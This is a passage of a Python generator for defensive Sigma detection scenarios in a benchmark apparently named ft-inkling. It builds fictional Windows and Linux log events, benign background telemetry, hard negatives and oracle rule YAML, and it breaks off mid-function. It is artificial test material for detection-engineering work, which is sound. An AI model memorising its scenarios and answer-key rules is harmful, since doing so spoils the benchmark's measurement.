"""Parametric defensive Sigma detection scenario generator for the ft-inkling benchmark."""

from __future__ import annotations

import random
from collections.abc import Callable
from dataclasses import dataclass
from typing import Any

import yaml

from competition.ft_inkling.repair_tasks import build_repair_variant, split_triage_samples
from competition.ft_inkling.schemas import SCHEMAS

_SPLIT_DEFAULTS: dict[str, int] = {
    "train": 1000,
    "eval": 100,
    "fresh": 60,
}

_SPLIT_SEED_OFFSET: dict[str, int] = {
    "train": 1009,
    "eval": 2027,
    "fresh": 3041,
}

_STD_WIN_USERS: tuple[str, ...] = (
    "CORP\\alice",
    "CORP\\bob",
    "CORP\\carol",
    "CORP\\dave",
    "CORP\\erin",
    "CORP\\frank",
    "CORP\\grace",
    "CORP\\heidi",
    "CORP\\ivan",
    "CORP\\judy",
)

_SVC_WIN_USERS: tuple[str, ...] = (
    "CORP\\svc_backup",
    "CORP\\svc_deploy",
    "CORP\\svc_monitor",
    "CORP\\svc_patch",
    "CORP\\svc_iam",
    "CORP\\svc_imaging",
    "CORP\\svc_sync",
    "CORP\\svc_logon",
    "CORP\\ops_admin",
    "CORP\\net_admin",
    "CORP\\sec_admin",
    "CORP\\helpdesk_admin",
    "CORP\\dba_svc",
    "CORP\\ci_runner",
    "CORP\\ad_health",
)

_EXT_DOMAINS: tuple[str, ...] = (
    "cdn-sync.example",
    "files-drop.test",
    "update-node.example",
    "telemetry-gw.test",
    "mirror-edge.example",
    "assets-dl.test",
    "relay-hub.example",
    "pkg-stage.test",
    "api-ingest.example",
    "cloud-bin.test",
)

_INT_DOMAINS: tuple[str, ...] = (
    "dc01.corp.local",
    "dc02.corp.local",
    "pki.corp.local",
    "intranet.corp.local",
    "repo.corp.local",
    "files01.corp.local",
    "sql01.corp.local",
    "wsus.corp.local",
    "helpdesk.corp.local",
    "ca01.corp.local",
    "git.corp.local",
    "updates.corp.local",
    "docs.corp.local",
)

_LINUX_USERS: tuple[tuple[str, int], ...] = (
    ("alice", 1000),
    ("bob", 1001),
    ("carol", 1002),
    ("dave", 1003),
    ("erin", 1004),
    ("frank", 1005),
    ("grace", 1006),
    ("heidi", 1007),
)

_WIN_PAYLOAD_NAMES: tuple[str, ...] = (
    "diag_update",
    "sync_helper",
    "cache_loader",
    "report_agent",
    "telemetry_mod",
    "net_probe",
    "stage_pkg",
    "util_runner",
)

_EXT_NET_PREFIXES: tuple[str, ...] = ("192.0.2.", "198.51.100.", "203.0.113.")
_INT_NET_PREFIXES: tuple[str, ...] = ("10.10.", "172.16.4.", "192.168.20.")


@dataclass(frozen=True)
class ScenarioBlueprint:
    """Intermediate output returned by a parametric family builder."""

    title: str
    description: str
    requirements: list[str]
    positives: list[dict[str, Any]]
    hard_negatives: list[dict[str, Any]]
    detection: dict[str, Any]
    level: str = "high"


@dataclass(frozen=True)
class FamilySpec:
    """Metadata and generator callable for a single detection scenario family."""

    family_id: str
    split: str
    tactic: str
    schema: str
    builder: Callable[[random.Random], ScenarioBlueprint]


def _rand_ext_ip(rng: random.Random) -> str:
    """Return an RFC 5737 TEST-NET IPv4 address."""
    prefix = rng.choice(_EXT_NET_PREFIXES)
    return f"{prefix}{rng.randint(10, 240)}"


def _rand_int_ip(rng: random.Random) -> str:
    """Return an RFC 1918 private IPv4 address."""
    choice = rng.randrange(3)
    if choice == 0:
        return f"10.{rng.randint(0, 20)}.{rng.randint(1, 250)}.{rng.randint(10, 240)}"
    if choice == 1:
        return f"172.16.{rng.randint(1, 30)}.{rng.randint(10, 240)}"
    return f"192.168.{rng.randint(1, 40)}.{rng.randint(10, 240)}"


def _rand_user(rng: random.Random) -> str:
    """Return a generic fictional Windows domain username."""
    return rng.choice(_STD_WIN_USERS)


def _short_user(win_user: str) -> str:
    """Extract the bare username component from a DOMAIN\\user string."""
    return win_user.split("\\", 1)[-1]


def _rand_ext_domain(rng: random.Random) -> str:
    """Return a safe reserved-TLD external hostname."""
    sub = rng.choice(("dl", "edge", "cdn", "node", "api", "box", "sync", "static"))
    return f"{sub}{rng.randint(1, 9)}.{rng.choice(_EXT_DOMAINS)}"


def _rand_payload(rng: random.Random, ext: str = "") -> str:
    """Return a benign-looking placeholder filename with optional extension."""
    stem = f"{rng.choice(_WIN_PAYLOAD_NAMES)}_{rng.randint(10, 99)}"
    return f"{stem}.{ext}" if ext else stem


def _phrase_ticket(rng: random.Random, summary: str, context: str) -> str:
    """Vary analyst ticket phrasing across five distinct defensive writing styles."""
    style = rng.randrange(5)
    if style == 0:
        return f"SOC detection request: {summary} {context}"
    if style == 1:
        return (
            f"Incident response follow-up: {summary} Our telemetry review noted that {context[0].lower()}{context[1:]}"
        )
    if style == 2:
        return f"Threat-hunting rule specification: {summary} {context}"
    if style == 3:
        return (
            f"Detection engineering ticket: {summary} To keep alert fatigue at zero, {context[0].lower()}{context[1:]}"
        )
    return f"Purple-team validation coverage needed: {summary} {context}"


def _sample_events(
    rng: random.Random,
    templates: list[dict[str, Any]],
    low: int,
    high: int,
) -> list[dict[str, Any]]:
    """Return between low and high events while covering every template at least once."""
    target = rng.randint(low, high)
    selected: list[dict[str, Any]] = []
    if len(templates) <= target:
        selected.extend(dict(item) for item in templates)
        while len(selected) < target:
            selected.append(dict(rng.choice(templates)))
    else:
        chosen = rng.sample(templates, target)
        selected.extend(dict(item) for item in chosen)
    return selected


def _wpc_event(
    *,
    image: str,
    orig: str,
    cmd: str,
    parent: str,
    parent_cmd: str,
    user: str,
    integrity: str = "Medium",
    cwd: str = "C:\\Windows\\System32\\",
    label: int = 0,
    hard_negative: bool = False,
) -> dict[str, Any]:
    """Construct a complete windows_process_creation event dictionary."""
    return {
        "label": label,
        "hard_negative": hard_negative,
        "Image": image,
        "OriginalFileName": orig,
        "CommandLine": cmd,
        "ParentImage": parent,
        "ParentCommandLine": parent_cmd,
        "User": user,
        "IntegrityLevel": integrity,
        "CurrentDirectory": cwd,
    }


def _wnc_event(
    *,
    image: str,
    user: str,
    proto: str,
    src_ip: str,
    dst_ip: str,
    dst_port: int,
    dst_host: str,
    initiated: str = "true",
    label: int = 0,
    hard_negative: bool = False,
) -> dict[str, Any]:
    """Construct a complete windows_network_connection event dictionary."""
    return {
        "label": label,
        "hard_negative": hard_negative,
        "Image": image,
        "User": user,
        "Protocol": proto,
        "SourceIp": src_ip,
        "DestinationIp": dst_ip,
        "DestinationPort": int(dst_port),
        "DestinationHostname": dst_host,
        "Initiated": initiated,
    }


def _wrs_event(
    *,
    image: str,
    target: str,
    details: str,
    user: str,
    event_type: str = "SetValue",
    label: int = 0,
    hard_negative: bool = False,
) -> dict[str, Any]:
    """Construct a complete windows_registry_set event dictionary."""
    return {
        "label": label,
        "hard_negative": hard_negative,
        "EventType": event_type,
        "Image": image,
        "TargetObject": target,
        "Details": details,
        "User": user,
    }


def _la_event(
    *,
    exe: str,
    comm: str,
    cmdline: str,
    uid: int,
    auid: int,
    parent_exe: str,
    cwd: str,
    key: str = "execve_monitor",
    ev_type: str = "EXECVE",
    label: int = 0,
    hard_negative: bool = False,
) -> dict[str, Any]:
    """Construct a complete linux_auditd event dictionary."""
    return {
        "label": label,
        "hard_negative": hard_negative,
        "type": ev_type,
        "exe": exe,
        "comm": comm,
        "cmdline": cmdline,
        "uid": int(uid),
        "auid": int(auid),
        "parent_exe": parent_exe,
        "cwd": cwd,
        "key": key,
    }


def _render_oracle_yaml(
    title: str,
    description: str,
    schema_name: str,
    detection: dict[str, Any],
    level: str,
    tactic: str,
) -> str:
    """Serialize a valid Sigma rule YAML document for a scenario."""
    schema = SCHEMAS[schema_name]
    logsource: dict[str, str] = {"product": schema.product}
    if schema.category is not None:
        logsource["category"] = schema.category
    if schema.service is not None:
        logsource["service"] = schema.service

    doc = {
        "title": title,
        "status": "test",
        "description": description,
        "tags": [f"attack.{tactic}"],
        "logsource": logsource,
        "detection": detection,
        "falsepositives": ["Authorized administrative or service automation explicitly excluded"],
        "level": level,
    }
    return yaml.safe_dump(doc, sort_keys=False, width=120)


# ---------------------------------------------------------------------------
# Background benign telemetry generators (zero collision with any family)
# ---------------------------------------------------------------------------


def _bg_wpc(rng: random.Random, count: int) -> list[dict[str, Any]]:
    """Generate routine benign Windows process creation background logs."""
    user = _rand_user(rng)
    short = _short_user(user)
    pool: list[Callable[[], dict[str, Any]]] = [
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\svchost.exe",
            orig="svchost.exe",
            cmd="svchost.exe -k netsvcs -p -s Schedule",
            parent="C:\\Windows\\System32\\services.exe",
            parent_cmd="C:\\Windows\\System32\\services.exe",
            user="NT AUTHORITY\\SYSTEM",
            integrity="System",
        ),
        lambda: _wpc_event(
            image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
            orig="chrome.exe",
            cmd='"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer',
            parent="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
            parent_cmd='"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe"',
            user=_rand_user(rng),
            cwd=f"C:\\Users\\{short}\\",
        ),
        lambda: _wpc_event(
            image="C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
            orig="msedge.exe",
            cmd='"C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe" --profile-directory=Default',
            parent="C:\\Windows\\explorer.exe",
            parent_cmd="C:\\Windows\\explorer.exe",
            user=_rand_user(rng),
            cwd=f"C:\\Users\\{short}\\Desktop\\",
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\taskhostw.exe",
            orig="taskhostw.exe",
            cmd="taskhostw.exe LocalUser",
            parent="C:\\Windows\\System32\\svchost.exe",
            parent_cmd="svchost.exe -k netsvcs",
            user=_rand_user(rng),
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\SearchIndexer.exe",
            orig="SearchIndexer.exe",
            cmd="C:\\Windows\\System32\\SearchIndexer.exe /Embedding",
            parent="C:\\Windows\\System32\\services.exe",
            parent_cmd="C:\\Windows\\System32\\services.exe",
            user="NT AUTHORITY\\SYSTEM",
            integrity="System",
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\RuntimeBroker.exe",
            orig="RuntimeBroker.exe",
            cmd="C:\\Windows\\System32\\RuntimeBroker.exe -Embedding",
            parent="C:\\Windows\\System32\\svchost.exe",
            parent_cmd="svchost.exe -k DcomLaunch",
            user=_rand_user(rng),
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\dllhost.exe",
            orig="dllhost.exe",
            cmd="C:\\Windows\\System32\\dllhost.exe /Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}",
            parent="C:\\Windows\\System32\\svchost.exe",
            parent_cmd="svchost.exe -k DcomLaunch",
            user=_rand_user(rng),
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\conhost.exe",
            orig="conhost.exe",
            cmd="\\??\\C:\\Windows\\System32\\conhost.exe 0xffffffff -ForceV1",
            parent="C:\\Windows\\System32\\svchost.exe",
            parent_cmd="svchost.exe -k LocalServiceNetworkRestricted",
            user="NT AUTHORITY\\LOCAL SERVICE",
            integrity="System",
        ),
        lambda: _wpc_event(
            image="C:\\Program Files\\Git\\cmd\\git.exe",
            orig="git.exe",
            cmd="git.exe status --porcelain",
            parent="C:\\Program Files\\Microsoft VS Code\\Code.exe",
            parent_cmd='"C:\\Program Files\\Microsoft VS Code\\Code.exe"',
            user=_rand_user(rng),
            cwd=f"C:\\Users\\{short}\\Projects\\app\\",
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\spoolsv.exe",
            orig="spoolsv.exe",
            cmd="C:\\Windows\\System32\\spoolsv.exe",
            parent="C:\\Windows\\System32\\services.exe",
            parent_cmd="C:\\Windows\\System32\\services.exe",
            user="NT AUTHORITY\\SYSTEM",
            integrity="System",
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\audiodg.exe",
            orig="audiodg.exe",
            cmd="C:\\Windows\\System32\\audiodg.exe 0x2a4",
            parent="C:\\Windows\\System32\\svchost.exe",
            parent_cmd="svchost.exe -k LocalServiceNetworkRestricted",
            user="NT AUTHORITY\\LOCAL SERVICE",
            integrity="System",
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\ctfmon.exe",
            orig="ctfmon.exe",
            cmd="ctfmon.exe /n",
            parent="C:\\Windows\\System32\\svchost.exe",
            parent_cmd="svchost.exe -k netsvcs",
            user=_rand_user(rng),
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\sihost.exe",
            orig="sihost.exe",
            cmd="sihost.exe",
            parent="C:\\Windows\\System32\\svchost.exe",
            parent_cmd="svchost.exe -k netsvcs",
            user=_rand_user(rng),
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\smartscreen.exe",
            orig="smartscreen.exe",
            cmd="C:\\Windows\\System32\\smartscreen.exe -Embedding",
            parent="C:\\Windows\\System32\\svchost.exe",
            parent_cmd="svchost.exe -k DcomLaunch",
            user=_rand_user(rng),
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\msiexec.exe",
            orig="msiexec.exe",
            cmd="msiexec.exe /i C:\\ProgramData\\Packages\\corp_editor_2.4.msi /qn",
            parent="C:\\Windows\\System32\\services.exe",
            parent_cmd="C:\\Windows\\System32\\services.exe",
            user="NT AUTHORITY\\SYSTEM",
            integrity="System",
        ),
        lambda: _wpc_event(
            image="C:\\Windows\\System32\\fontdrvhost.exe",
            orig="fontdrvhost.exe",
            cmd="fontdrvhost.exe",
            parent="C:\\Windows\\System32\\wininit.exe",
            parent_cmd="wininit.exe",
            user="Font Driver Host\\UMFD-1",
            integrity="Low",
        ),
    ]
    return [rng.choice(pool)() for _ in range(count)]


def _bg_wnc(rng: random.Random, count: int) -> list[dict[str, Any]]:
    """Generate routine benign Windows network connection background logs."""
    pool: list[Callable[[], dict[str, Any]]] = [
        lambda: _wnc_event(
            image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
            user=_rand_user(rng),
            proto="tcp",
            src_ip=_rand_int_ip(rng),
            dst_ip=_rand_ext_ip(rng),
            dst_port=443,
            dst_host=_rand_ext_domain(rng),
        ),
        lambda: _wnc_event(
            image="C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
            user=_rand_user(rng),
            proto="tcp",
            src_ip=_rand_int_ip(rng),
            dst_ip=_rand_int_ip(rng),
            dst_port=443,
            dst_host="intranet.corp.local",
        ),
        lambda: _wnc_event(
            image="C:\\Windows\\System32\\svchost.exe",
            user="NT AUTHORITY\\NETWORK SERVICE",
            proto="udp",
            src_ip=_rand_int_ip(rng),
            dst_ip="10.10.0.53",
            dst_port=53,
            dst_host="dc01.corp.local",
        ),
        lambda: _wnc_event(
            image="C:\\Windows\\System32\\svchost.exe",
            user="NT AUTHORITY\\LOCAL SERVICE",
            proto="udp",
            src_ip=_rand_int_ip(rng),
            dst_ip="10.10.0.123",
            dst_port=123,
            dst_host="ntp.corp.local",
        ),
        lambda: _wnc_event(
            image="C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
            user=_rand_user(rng),
            proto="tcp",
            src_ip=_rand_int_ip(rng),
            dst_ip=_rand_int_ip(rng),
            dst_port=443,
            dst_host="mail.corp.local",
        ),
        lambda: _wnc_event(
            image="C:\\Program Files\\Microsoft VS Code\\Code.exe",
            user=_rand_user(rng),
            proto="tcp",
            src_ip=_rand_int_ip(rng),
            dst_ip=_rand_ext_ip(rng),
            dst_port=443,
            dst_host="pkg-stage.test",
        ),
        lambda: _wnc_event(
            image="C:\\Program Files\\Git\\mingw64\\bin\\git-remote-https.exe",
            user=_rand_user(rng),
            proto="tcp",
            src_ip=_rand_int_ip(rng),
            dst_ip=_rand_int_ip(rng),
            dst_port=443,
            dst_host="git.corp.local",
        ),
        lambda: _wnc_event(
            image="C:\\Windows\\System32\\mstsc.exe",
            user="CORP\\ops_admin",
            proto="tcp",
            src_ip=_rand_int_ip(rng),
            dst_ip=_rand_int_ip(rng),
            dst_port=3389,
            dst_host="files01.corp.local",
        ),
        lambda: _wnc_event(
            image="C:\\Windows\\System32\\svchost.exe",
            user="NT AUTHORITY\\SYSTEM",
            proto="tcp",
            src_ip=_rand_int_ip(rng),
            dst_ip=_rand_int_ip(rng),
            dst_port=8530,
            dst_host="wsus.corp.local",
        ),
        lambda: _wnc_event(
            image="C:\\Windows\\System32\\spoolsv.exe",
            user="NT AUTHORITY\\SYSTEM",
            proto="tcp",
            src_ip=_rand_int_ip(rng),
            dst_ip=_rand_int_ip(rng),
            dst_port=9100,
            dst_host="printer01.corp.local",
        ),
        lambda: _wnc_event(
            image="C:\\Program Files\\Microsoft SQL Server\\Client SDK\\ODBC\\sqlcmd.exe",
            user="CORP\\dba_svc",
            proto="tcp",
            src_ip=_rand_int_ip(rng),
            dst_ip=_rand_int_ip(rng),
            dst_port=1433,
            dst_host="sql01.corp.local",
        ),
        lambda: _wnc_event(
            image="C:\\Windows\\System32\\svchost.exe",
            user="NT AUTHORITY\\NETWORK SERVICE",
            proto="tcp",
            src_ip=_rand_int_ip(rng),
            dst_ip=_rand_int_ip(rng),
            dst_port=88,
            dst_host="dc01.corp.local",
        ),
    ]
    return [rng.choice(pool)() for _ in range(count)]


def _bg_wrs(rng: random.Random, count: int) -> list[dict[str, Any]]:
    """Generate routine benign Windows registry modification background logs."""
    pool: list[Callable[[], dict[str, Any]]] = [
        lambda: _wrs_event(
            image="C:\\Windows\\explorer.exe",
            target="HKU\\S-1-5-21-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist\\Count\\Run",
            details="Binary Data",
            user=_rand_user(rng),
        ),
        lambda: _wrs_event(
            image="C:\\Windows\\explorer.exe",
            target="HKU\\S-1-5-21-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RecentDocs\\.docx\\MRUListEx",
            details="Binary Data",
            user=_rand_user(rng),
        ),
        lambda: _wrs_event(
            image="C:\\Windows\\System32\\svchost.exe",
            target="HKLM\\System\\CurrentControlSet\\Services\\bam\\State\\UserSettings\\S-1-5-21-1001\\Device\\HarddiskVolume3\\chrome.exe",
            details="Binary Data",
            user="NT AUTHORITY\\SYSTEM",
        ),
        lambda: _wrs_event(
            image="C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
            target="HKU\\S-1-5-21-1001\\Software\\Google\\Chrome\\PreferenceMACs\\Default\\homepage",
            details="4A7F9B2C1D0E8F11",
            user=_rand_user(rng),
        ),
        lambda: _wrs_event(
            image="C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
            target="HKU\\S-1-5-21-1001\\Software\\Microsoft\\Edge\\BLBeacon\\version",
            details="126.0.2592.68",
            user=_rand_user(rng),
        ),
        lambda: _wrs_event(
            image="C:\\Windows\\System32\\svchost.exe",
            target="HKLM\\System\\CurrentControlSet\\Services\\Tcpip\\Parameters\\Interfaces\\{11A2B3C4}\\DhcpIPAddress",
            details=_rand_int_ip(rng),
            user="NT AUTHORITY\\SYSTEM",
        ),
        lambda: _wrs_event(
            image="C:\\Windows\\System32\\SystemSettings.exe",
            target="HKU\\S-1-5-21-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Themes\\Personalize\\AppsUseLightTheme",
            details="DWORD (0x00000000)",
            user=_rand_user(rng),
        ),
        lambda: _wrs_event(
            image="C:\\Windows\\System32\\svchost.exe",
            target="HKU\\S-1-5-21-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\PushNotifications\\ToastEnabled",
            details="DWORD (0x00000001)",
            user=_rand_user(rng),
        ),
        lambda: _wrs_event(
            image="C:\\Windows\\System32\\svchost.exe",
            target="HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\WindowsUpdate\\Auto Update\\Results\\Detect\\LastSuccessTime",
            details="2026-12-03 08:15:00",
            user="NT AUTHORITY\\SYSTEM",
        ),
        lambda: _wrs_event(
            image="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            target="HKU\\S-1-5-21-1001\\Software\\Microsoft\\Office\\16.0\\Common\\General\\ShownFirstRunOptin",
            details="DWORD (0x00000001)",
            user=_rand_user(rng),
        ),
        lambda: _wrs_event(
            image="C:\\Windows\\System32\\svchost.exe",
            target="HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\DeliveryOptimization\\Usage\\MonthlyUploadBytes",
            details="DWORD (0x00001024)",
            user="NT AUTHORITY\\NETWORK SERVICE",
        ),
        lambda: _wrs_event(
            image="C:\\Windows\\System32\\SearchIndexer.exe",
            target="HKLM\\Software\\Microsoft\\Windows Search\\Gather\\Windows\\SystemIndex\\LastCrawlTime",
            details="DWORD (0x00000412)",
            user="NT AUTHORITY\\SYSTEM",
        ),
    ]
    return [rng.choice(pool)() for _ in range(count)]


def _bg_la(rng: random.Random, count: int) -> list[dict[str, Any]]:
    """Generate routine benign Linux auditd background logs."""
    pool: list[Callable[[], dict[str, Any]]] = [
        lambda: _la_event(
            exe="/usr/bin/ls",
            comm="ls",
            cmdline="ls -la /var/log/app",
            uid=1001,
            auid=1001,
            parent_exe="/usr/bin/bash",
            cwd="/home/bob",
            key="shell_cmds",
        ),
        lambda: _la_event(
            exe="/usr/bin/ps",
            comm="ps",
            cmdline="ps aux",
            uid=1002,
            auid=1002,
            parent_exe="/usr/bin/bash",
            cwd="/home/carol",
            key="shell_cmds",
        ),
        lambda: _la_event(
            exe="/usr/bin/df",
            comm="df",
            cmdline="df -h /var",
            uid=0,
            auid=0,
            parent_exe="/usr/sbin/cron",
            cwd="/",
            key="sys_monitor",
        ),
        lambda: _la_event(
            exe="/usr/bin/git",
            comm="git",
            cmdline="git pull --ff-only origin main",
            uid=1000,
            auid=1000,
            parent_exe="/usr/bin/bash",
            cwd="/home/alice/repo",
            key="dev_activity",
        ),
        lambda: _la_event(
            exe="/usr/bin/journalctl",
            comm="journalctl",
            cmdline="journalctl -u nginx --since today",
            uid=0,
            auid=1003,
            parent_exe="/usr/bin/sudo",
            cwd="/home/dave",
            key="admin_audit",
        ),
        lambda: _la_event(
            exe="/usr/bin/ss",
            comm="ss",
            cmdline="ss -tuln",
            uid=1004,
            auid=1004,
            parent_exe="/usr/bin/bash",
            cwd="/home/erin",
            key="net_diag",
        ),
        lambda: _la_event(
            exe="/usr/bin/ip",
            comm="ip",
            cmdline="ip addr show eth0",
            uid=0,
            auid=0,
            parent_exe="/usr/lib/systemd/systemd",
            cwd="/",
            key="net_diag",
        ),
        lambda: _la_event(
            exe="/usr/bin/free",
            comm="free",
            cmdline="free -m",
            uid=995,
            auid=995,
            parent_exe="/usr/bin/node_exporter",
            cwd="/opt/metrics",
            key="sys_monitor",
        ),
        lambda: _la_event(
            exe="/usr/bin/uptime",
            comm="uptime",
            cmdline="uptime -p",
            uid=1005,
            auid=1005,
            parent_exe="/usr/bin/bash",
            cwd="/home/frank",
            key="shell_cmds",
        ),
        lambda: _la_event(
            exe="/usr/bin/awk",
            comm="awk",
            cmdline="awk '{print $1}' /var/log/nginx/access.log",
            uid=1006,
            auid=1006,
            parent_exe="/usr/bin/bash",
            cwd="/var/log/nginx",
            key="log_review",
        ),
        lambda: _la_event(
            exe="/usr/bin/stat",
            comm="stat",
            cmdline="stat /etc/hosts",
            uid=1000,
            auid=1000,
            parent_exe="/usr/bin/bash",
            cwd="/home/alice",
            key="shell_cmds",
        ),
        lambda: _la_event(
            exe="/usr/bin/uname",
            comm="uname",
            cmdline="uname -a",
            uid=1001,
            auid=1001,
            parent_exe="/usr/bin/bash",
            cwd="/home/bob",
            key="shell_cmds",
        ),
    ]
    return [rng.choice(pool)() for _ in range(count)]


# ---------------------------------------------------------------------------
# Reusable parametric family constructors for clean, diverse Sigma structures
# ---------------------------------------------------------------------------


def _make_wpc_cmd_family(
    rng: random.Random,
    *,
    title: str,
    summary: str,
    images: list[tuple[str, str]],
    cmd_variants: list[tuple[str, str]],
    req_cmd_groups: list[tuple[str, list[str]]],
    benign_cmds: list[str],
    exclude_users: list[str] | None = None,
    exclude_parents: list[tuple[str, str]] | None = None,
    exclude_cmd_tokens: list[str] | None = None,
    require_parents: list[tuple[str, str]] | None = None,
    level: str = "high",
) -> ScenarioBlueprint:
    """Build a windows_process_creation family with parametric exclusions and decoys."""
    excl_users = exclude_users or []
    excl_parents = exclude_parents or []
    excl_tokens = exclude_cmd_tokens or []
    req_parents = require_parents or []

    default_parents = [
        ("C:\\Windows\\System32\\cmd.exe", "cmd.exe /c run.bat"),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -NoProfile"),
        ("C:\\Windows\\explorer.exe", "C:\\Windows\\explorer.exe"),
    ]
    active_parents = req_parents if req_parents else default_parents

    positives: list[dict[str, Any]] = []
    for idx, (cmd_text, cwd) in enumerate(cmd_variants):
        img_path, orig_name = images[idx % len(images)]
        p_img, p_cmd = active_parents[idx % len(active_parents)]
        usr = _rand_user(rng)
        positives.append(
            _wpc_event(
                image=img_path,
                orig=orig_name,
                cmd=cmd_text,
                parent=p_img,
                parent_cmd=p_cmd,
                user=usr,
                integrity="Medium",
                cwd=cwd,
                label=1,
                hard_negative=False,
            )
        )

    hard_negs: list[dict[str, Any]] = []
    # 1. Near-miss benign invocations of the exact same binary without required flags.
    for idx, bcmd in enumerate(benign_cmds):
        img_path, orig_name = images[idx % len(images)]
        p_img, p_cmd = active_parents[idx % len(active_parents)]
        hard_negs.append(
            _wpc_event(
                image=img_path,
                orig=orig_name,
                cmd=bcmd,
                parent=p_img,
                parent_cmd=p_cmd,
                user=_rand_user(rng),
                cwd="C:\\Windows\\System32\\",
                label=0,
                hard_negative=True,
            )
        )
    # 2. Exact attack command executed by excluded user(s).
    for idx, ex_user in enumerate(excl_users):
        img_path, orig_name = images[idx % len(images)]
        cmd_text, cwd = cmd_variants[idx % len(cmd_variants)]
        p_img, p_cmd = active_parents[idx % len(active_parents)]
        hard_negs.append(
            _wpc_event(
                image=img_path,
                orig=orig_name,
                cmd=cmd_text,
                parent=p_img,
                parent_cmd=p_cmd,
                user=ex_user,
                integrity="System" if "SYSTEM" in ex_user else "High",
                cwd=cwd,
                label=0,
                hard_negative=True,
            )
        )
    # 3. Exact attack command spawned by excluded parent(s).
    for idx, (ep_img, ep_cmd) in enumerate(excl_parents):
        img_path, orig_name = images[idx % len(images)]
        cmd_text, cwd = cmd_variants[idx % len(cmd_variants)]
        hard_negs.append(
            _wpc_event(
                image=img_path,
                orig=orig_name,
                cmd=cmd_text,
                parent=ep_img,
                parent_cmd=ep_cmd,
                user=_rand_user(rng),
                integrity="High",
                cwd=cwd,
                label=0,
                hard_negative=True,
            )
        )
    # 4. Attack command containing excluded trusted token/domain/path.
    for idx, tok in enumerate(excl_tokens):
        img_path, orig_name = images[idx % len(images)]
        cmd_text, cwd = cmd_variants[idx % len(cmd_variants)]
        p_img, p_cmd = active_parents[idx % len(active_parents)]
        hard_negs.append(
            _wpc_event(
                image=img_path,
                orig=orig_name,
                cmd=f"{cmd_text} {tok}",
                parent=p_img,
                parent_cmd=p_cmd,
                user=_rand_user(rng),
                cwd=cwd,
                label=0,
                hard_negative=True,
            )
        )
    # 5. If required parents exist, add attack command spawned by a non-matching parent.
    if req_parents:
        non_req_parents = [
            ("C:\\Windows\\System32\\services.exe", "C:\\Windows\\System32\\services.exe"),
            ("C:\\Windows\\System32\\svchost.exe", "svchost.exe -k netsvcs"),
            ("C:\\Windows\\explorer.exe", "C:\\Windows\\explorer.exe"),
        ]
        for idx, (np_img, np_cmd) in enumerate(non_req_parents):
            img_path, orig_name = images[idx % len(images)]
            cmd_text, cwd = cmd_variants[idx % len(cmd_variants)]
            hard_negs.append(
                _wpc_event(
                    image=img_path,
                    orig=orig_name,
                    cmd=cmd_text,
                    parent=np_img,
                    parent_cmd=np_cmd,
                    user=_rand_user(rng),
                    cwd=cwd,
                    label=0,
                    hard_negative=True,
                )
            )

    detection: dict[str, Any] = {}
    sel_names: list[str] = []
    img_suffixes = sorted({"\\" + img.rsplit("\\", 1)[-1] for img, _ in images})
    detection["selection_img"] = {
        "Image|endswith": img_suffixes[0] if len(img_suffixes) == 1 else img_suffixes,
    }
    sel_names.append("selection_img")

    if req_parents:
        par_suffixes = sorted({"\\" + p.rsplit("\\", 1)[-1] for p, _ in req_parents})
        detection["selection_parent"] = {
            "ParentImage|endswith": par_suffixes[0] if len(par_suffixes) == 1 else par_suffixes,
        }
        sel_names.append("selection_parent")

    for g_idx, (mode, tokens) in enumerate(req_cmd_groups):
        key = f"selection_cmd_{g_idx + 1}"
        field_key = "CommandLine|contains|all" if mode == "all" else "CommandLine|contains"
        detection[key] = {field_key: tokens[0] if len(tokens) == 1 else tokens}
        sel_names.append(key)

    filter_names: list[str] = []
    if excl_users:
        detection["filter_user"] = {"User": excl_users[0] if len(excl_users) == 1 else excl_users}
        filter_names.append("filter_user")
    if excl_parents:
        ep_suffixes = sorted({"\\" + p.rsplit("\\", 1)[-1] for p, _ in excl_parents})
        detection["filter_parent"] = {
            "ParentImage|endswith": ep_suffixes[0] if len(ep_suffixes) == 1 else ep_suffixes,
        }
        filter_names.append("filter_parent")
    if excl_tokens:
        detection["filter_cmd"] = {
            "CommandLine|contains": excl_tokens[0] if len(excl_tokens) == 1 else excl_tokens,
        }
        filter_names.append("filter_cmd")

    sel_expr = " and ".join(sel_names)
    if len(filter_names) == 1:
        detection["condition"] = f"{sel_expr} and not {filter_names[0]}"
    elif len(filter_names) > 1:
        detection["condition"] = f"{sel_expr} and not 1 of filter_*"
    else:
        detection["condition"] = sel_expr

    bin_list = ", ".join(s.lstrip("\\") for s in img_suffixes)
    requirements = [f"Match Image ending with: {bin_list}."]
    if req_parents:
